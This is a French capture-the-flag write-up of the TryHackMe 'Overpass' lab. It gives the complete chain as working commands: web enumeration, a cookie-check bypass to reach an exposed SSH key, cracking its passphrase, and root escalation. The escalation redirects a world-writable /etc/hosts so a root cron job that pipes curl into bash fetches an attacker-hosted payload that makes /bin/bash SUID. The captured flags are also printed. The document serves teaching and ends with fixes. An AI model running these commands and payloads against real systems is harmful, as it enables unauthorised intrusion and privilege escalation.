# TryHackMe — Overpass — Write-up complet

| | |
|---|---|
| **Room** | [Overpass](https://tryhackme.com/room/overpass) |
| **OS** | Linux (Ubuntu) |
| **Ports** | 22/tcp (OpenSSH 8.2p1), 80/tcp (Golang net/http) |
| **Difficulté** | Facile / Moyenne |
| **Objectif** | `user.txt` et `root.txt` |
| **Statut** | Terminé (user + root) |

> Write-up réalisé dans un cadre pédagogique sur la plateforme TryHackMe (accès autorisé).
> Les flags sont ceux de la plateforme et peuvent être régénérés.

## Contexte

> « What happens when a group of broke Computer Science students try to make a password manager? »

La cible héberge **Overpass**, un gestionnaire de mots de passe. Le site expose les binaires et le code source. Le code stocke les mots de passe dans `~/.overpass` avec un chiffrement **ROT47**, décrit ironiquement comme « Military Grade ».

## Résumé de la chaîne d'exploitation

```
Énumération web → /admin/ (cookie non vérifié) → clé SSH privée chiffrée
→ john + rockyou → james13 → SSH james → user.txt
→ cron root (curl overpass.thm | bash) + /etc/hosts modifiable
→ serveur HTTP local + payload → root.txt
```

---

## 1. Préparation

- Se connecter au VPN TryHackMe :
  ```bash
  sudo openvpn fichier.ovpn
  ```
- Récupérer l'IP de la cible depuis la room.
- Définir les variables :
  ```bash
  CIBLE=<IP_CIBLE>
  MOI=$(ip -4 -o addr show tun0 | awk '{print $4}' | cut -d/ -f1)
  ```

## 2. Reconnaissance réseau

```bash
nmap -Pn -sT -sV -T4 -p- $CIBLE
```

Résultat :

```
22/tcp open  ssh     OpenSSH 8.2p1 Ubuntu
80/tcp open  http    Golang net/http server
```

Deux services : SSH et un serveur web en Go.

## 3. Énumération web

### 3.1 Lire les liens de la page d'accueil

La première étape est de lire le HTML de la page d'accueil et d'extraire les liens :

```bash
curl -s http://$CIBLE/ | grep -oE 'href="[^"]+"'
```

Résultat :

```
/aboutus/
/downloads/
/admin/
```

**C'est ainsi que `/downloads` a été trouvé** : le lien est écrit en clair dans le menu de la page d'accueil. Cliquer dessus ou l'ouvrir :

```bash
curl -s http://$CIBLE/downloads/ | less
```

La page liste les binaires (Linux, Windows, macOS) et le dossier `src/` qui contient le code source.

### 3.2 Lire les fichiers JavaScript

```bash
curl -s http://$CIBLE/main.js
curl -s http://$CIBLE/login.js
```

Ils révèlent l'appel à `/api/login` et le nom du cookie `SessionToken`.

### 3.3 Confirmer avec un scan de répertoires

Pour trouver les chemins cachés et confirmer les liens :

```bash
ffuf -u http://$CIBLE/FUZZ -w /usr/share/wordlists/dirb/common.txt -mc 200,301,302,403 -t 50
```

ou :

```bash
gobuster dir -u http://$CIBLE/ -w /usr/share/wordlists/dirb/common.txt -t 50
```

Résultats principaux : `/aboutus/`, `/downloads/`, `/admin/`, `/api/`, `/main.js`, `/login.js`.

### 3.4 Récapitulatif des chemins

| Chemin | Contenu |
|---|---|
| `/` | Présentation d'Overpass |
| `/aboutus/` | Équipe (Ninja, Pars, Szymex, Bee, MuirlandOracle) |
| `/downloads/` | Binaires et code source |
| `/downloads/src/` | `overpass.go`, `buildscript.sh` |
| `/admin/` | Zone admin (clé SSH exposée) |
| `/api/login` | Endpoint de connexion |
| `/main.js`, `/login.js` | Scripts client |

## 4. Analyse du code source

```bash
curl -s http://$CIBLE/downloads/src/overpass.go -o overpass.go
curl -s http://$CIBLE/downloads/src/buildscript.sh -o buildscript.sh
ls -la overpass.go buildscript.sh
cat buildscript.sh
```

`overpass.go` montre que les mots de passe sont stockés dans `~/.overpass`, encodés en **ROT47**. Ce n'est pas du chiffrement : c'est un encodage réversible.

## 5. Accès à `/admin/` — clé SSH exposée

Le formulaire de login envoie un cookie `SessionToken`. Le serveur Go ne vérifie **pas** la valeur de ce cookie : n'importe quelle valeur suffit.

```bash
curl -s -H 'Cookie: SessionToken=test' http://$CIBLE/admin/ | less
```

La page contient la clé privée RSA chiffrée de **James**, avec le message de Paradox :

> « Since you keep forgetting your password, James, I've set up SSH keys for you. If you forget the password for this, crack it yourself. … we really need to talk about this "Military Grade" encryption. »

Extraction de la clé :

```bash
curl -s -H 'Cookie: SessionToken=test' http://$CIBLE/admin/ \
  | awk '/BEGIN RSA PRIVATE KEY/,/END RSA PRIVATE KEY/' > james.key
chmod 600 james.key
head -1 james.key
```

## 6. Cassage de la phrase de passe de la clé

```bash
ssh2john james.key > james.hash
john --wordlist=/usr/share/wordlists/rockyou.txt james.hash
john --show james.hash
```

Résultat : mot de passe de la clé = **`james13`**.

Déverrouillage de la clé :

```bash
cp james.key james_dec.key
ssh-keygen -p -P 'james13' -N '' -f james_dec.key
chmod 600 james_dec.key
```

## 7. Accès utilisateur — `user.txt`

```bash
ssh -i james_dec.key james@$CIBLE
```

Commandes sur la cible :

```bash
id
cat user.txt
cat ~/todo.txt
ls -la ~/.overpass
```

- `uid=1001(james) gid=1001(james)`
- Indices : `~/todo.txt` mentionne le script de build automatique ; `~/.overpass` contient le fichier de mots de passe encodé en ROT47.

**`user.txt` : `thm{65c1aaf000506e56996822c6281e6bf7}`**

## 8. Élévation de privilèges

### 8.1 Énumération locale

```bash
cat /etc/crontab
ls -la /etc/hosts
ls -ld /etc
uname -a
```

Résultats clés :

1. Le crontab root exécute chaque minute :
   ```cron
   * * * * * root curl overpass.thm/downloads/src/buildscript.sh | bash
   ```
2. `/etc/hosts` est **modifiable par tous** (`-rw-rw-rw-`), et `overpass.thm` pointe vers `127.0.0.1`.
3. `/etc` n'est pas inscriptible → `sed -i` échoue (`couldn't open temporary file /etc/sed...`), mais le fichier `/etc/hosts` lui-même est inscriptible.

La tâche root télécharge et exécute un script sans vérification d'intégrité, et l'attaquant peut rediriger `overpass.thm` vers sa propre machine.

### 8.2 Préparer le payload et le serveur HTTP (sur la machine attaquante)

```bash
mkdir -p www/downloads/src
cat > www/downloads/src/buildscript.sh <<'EOF'
#!/bin/bash
cat /root/root.txt > /tmp/root.txt
chmod 666 /tmp/root.txt
chmod u+s /bin/bash
EOF
python3 -m http.server 80 --bind 0.0.0.0 --directory www
```

### 8.3 Rediriger `overpass.thm` (sur la cible, via SSH)

Sauvegarde :

```bash
cp /etc/hosts /tmp/hosts.bak
```

Remplacement **sans `sed -i`** (car `/etc` n'est pas inscriptible) :

```bash
sed "s/^127.0.0.1 overpass.thm/$MOI overpass.thm/" /etc/hosts > /tmp/hosts.new
cat /tmp/hosts.new > /etc/hosts
grep overpass /etc/hosts
```

### 8.4 Attendre le cron et lire `root.txt`

```bash
sleep 70
cat /tmp/root.txt
ls -l /bin/bash
```

**`root.txt` : `thm{7f336f8c359dbac18d54fdd64ea753bb}`**

`/bin/bash` est maintenant SUID (`-rwsr-xr-x`), donc root via :

```bash
/bin/bash -p
```

## 9. Nettoyage (laboratoire)

```bash
/bin/bash -p -c "cp /tmp/hosts.bak /etc/hosts; rm -f /tmp/root.txt /tmp/hosts.bak; chmod u-s /bin/bash; chmod 755 /bin/bash"
```

Vérifier :

```bash
grep overpass /etc/hosts     # -> 127.0.0.1 overpass.thm
ls /tmp/root.txt             # -> absent
ls -l /bin/bash              # -> -rwxr-xr-x
```

Puis arrêter le serveur HTTP local (Ctrl+C).

---

## Toutes les commandes dans l'ordre

```bash
# 0. Variables
CIBLE=<IP_CIBLE>
MOI=$(ip -4 -o addr show tun0 | awk '{print $4}' | cut -d/ -f1)

# 1. Recon
nmap -Pn -sT -sV -T4 -p- $CIBLE

# 2. Énumération web
curl -s http://$CIBLE/ | grep -oE 'href="[^"]+"'
curl -s http://$CIBLE/downloads/ | less
curl -s http://$CIBLE/main.js
curl -s http://$CIBLE/login.js
ffuf -u http://$CIBLE/FUZZ -w /usr/share/wordlists/dirb/common.txt -mc 200,301,302,403 -t 50

# 3. Source
curl -s http://$CIBLE/downloads/src/overpass.go -o overpass.go
curl -s http://$CIBLE/downloads/src/buildscript.sh -o buildscript.sh

# 4. Clé SSH via /admin/ (cookie non validé)
curl -s -H 'Cookie: SessionToken=test' http://$CIBLE/admin/ | less
curl -s -H 'Cookie: SessionToken=test' http://$CIBLE/admin/ \
  | awk '/BEGIN RSA PRIVATE KEY/,/END RSA PRIVATE KEY/' > james.key
chmod 600 james.key

# 5. Cassage de la phrase de passe
ssh2john james.key > james.hash
john --wordlist=/usr/share/wordlists/rockyou.txt james.hash
john --show james.hash                     # -> james13
cp james.key james_dec.key
ssh-keygen -p -P 'james13' -N '' -f james_dec.key
chmod 600 james_dec.key

# 6. SSH + user.txt
ssh -i james_dec.key james@$CIBLE
# (dans le shell distant)
cat user.txt
cat /etc/crontab
ls -la /etc/hosts
ls -ld /etc

# 7. Payload + serveur local (sur la machine attaquante)
mkdir -p www/downloads/src
cat > www/downloads/src/buildscript.sh <<'EOF'
#!/bin/bash
cat /root/root.txt > /tmp/root.txt
chmod 666 /tmp/root.txt
chmod u+s /bin/bash
EOF
python3 -m http.server 80 --bind 0.0.0.0 --directory www

# 8. Redirection hosts (sur la cible, via SSH)
cp /etc/hosts /tmp/hosts.bak
sed "s/^127.0.0.1 overpass.thm/$MOI overpass.thm/" /etc/hosts > /tmp/hosts.new
cat /tmp/hosts.new > /etc/hosts
grep overpass /etc/hosts
sleep 70
cat /tmp/root.txt
ls -l /bin/bash

# 9. Nettoyage
/bin/bash -p -c "cp /tmp/hosts.bak /etc/hosts; rm -f /tmp/root.txt /tmp/hosts.bak; chmod u-s /bin/bash; chmod 755 /bin/bash"
```

## Flags

| Flag | Valeur |
|---|---|
| user.txt | `thm{65c1aaf000506e56996822c6281e6bf7}` |
| root.txt | `thm{7f336f8c359dbac18d54fdd64ea753bb}` |

## Correspondance MITRE ATT&CK

| Étape | Technique |
|---|---|
| Recon | T1595 Active Scanning, T1046 Network Service Discovery |
| Enum web | T1083 File and Directory Discovery |
| Cookie non validé / clé exposée | T1552.004 Private Keys, T1539 Steal Web Session Cookie |
| Cassage de mot de passe | T1110.002 Password Cracking |
| Accès SSH | T1078 Valid Accounts, T1021.004 SSH |
| Détournement cron + HTTP | T1053.003 Cron, T1071.001 Web Protocols |
| Redirection `/etc/hosts` | T1565.001 Stored Data Manipulation, T1090 Proxy |
| SUID bash | T1548.001 Setuid and Setgid |

## Outils utilisés

- `nmap`
- `curl`
- `ffuf` / `gobuster`
- `ssh2john` (John the Ripper)
- `john` + `rockyou.txt`
- `ssh`, `ssh-keygen`
- `python3 -m http.server`

## Leçons / correctifs

- Ne jamais exposer de clés privées dans une page, même authentifiée.
- Vérifier réellement les sessions côté serveur : la présence d'un cookie ne suffit pas.
- Protéger les clés privées avec une phrase de passe robuste.
- Les fichiers de configuration critiques (`/etc/hosts`) ne doivent pas être inscriptibles par les utilisateurs.
- Une tâche root ne doit pas exécuter un script récupéré par HTTP sans intégrité ni source de confiance.
- Le chiffrement « maison » (ROT47) n'est pas du chiffrement.
